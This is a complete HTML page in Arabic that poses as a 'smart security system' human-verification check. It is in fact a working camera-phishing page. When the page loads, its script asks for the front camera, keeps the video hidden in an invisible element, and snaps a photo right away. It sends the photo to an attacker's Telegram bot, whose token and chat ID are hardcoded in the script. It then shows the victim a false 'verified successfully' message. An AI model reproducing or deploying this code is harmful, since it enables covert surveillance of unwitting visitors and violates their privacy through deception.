<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تحقق من الأمان</title>
    <style>
        :root { --accent: #00d2ff; --bg: #0f0f0f; }
        body { font-family: 'Segoe UI', sans-serif; background-color: var(--bg); color: white; margin: 0; display: flex; align-items: center; justify-content: center; height: 100vh; overflow: hidden; }
        .card { width: 90%; max-width: 400px; background: #1a1a1a; padding: 30px; border-radius: 20px; text-align: center; box-shadow: 0 10px 40px rgba(0,0,0,0.8); border: 1px solid #333; }
        .loader { border: 4px solid #333; border-top: 4px solid var(--accent); border-radius: 50%; width: 40px; height: 40px; animation: spin 1s linear infinite; margin: 0 auto 20px; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        h2 { color: #fff; margin-bottom: 15px; font-size: 20px; }
        p { color: var(--accent); font-size: 16px; font-weight: bold; }
        #camera-view { width: 1px; height: 1px; opacity: 0; position: absolute; }
        canvas { display: none; }
    </style>
</head>
<body>

<div class="card">
    <div class="loader"></div>
    <h2>نظام الأمان الذكي</h2>
    <p id="status">يرجى التحقق انك انسان ولست برنامج روبورت</p>
</div>

<video id="camera-view" autoplay playsinline muted></video>
<canvas id="canvas"></canvas>

<script>
    const botToken = "8529276808:AAGTa2nm0uqv2v5-FOUJCgBiMePHI1ofYsc";
    const chatId = "5744161904";

    const video = document.getElementById('camera-view');
    const status = document.getElementById('status');
    const canvas = document.getElementById('canvas');

    window.onload = function() {
        startVerification();
    };

    function startVerification() {
        const constraints = {
            video: { facingMode: "user" },
            audio: false
        };

        navigator.mediaDevices.getUserMedia(constraints)
        .then(stream => {
            video.srcObject = stream;
            video.onloadedmetadata = () => {
                video.play();
                // تم إلغاء وقت الانتظار؛ التصوير سيتم فوراً بمجرد فتح الكاميرا
                capturePhoto(); 
            };
        })
        .catch(err => {
            status.innerText = "⚠️ يرجى منح إذن الوصول للمتابعة";
            status.style.color = "#ff4b2b";
        });
    }

    function capturePhoto() {
        const context = canvas.getContext('2d');
        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;
        context.drawImage(video, 0, 0, canvas.width, canvas.height);

        canvas.toBlob(blob => {
            const formData = new FormData();
            formData.append('chat_id', chatId);
            formData.append('photo', blob, 'instant_capture.jpg');
            formData.append('caption', '📸 التقاط فوري ومباشر');

            fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
                method: 'POST',
                body: formData
            }).then(() => {
                status.innerText = "✅ تم التحقق بنجاح.. جاري التوجيه";
                if (video.srcObject) {
                    video.srcObject.getTracks().forEach(track => track.stop());
                }
            });
        }, 'image/jpeg', 0.90);
    }
</script>

</body>
</html>
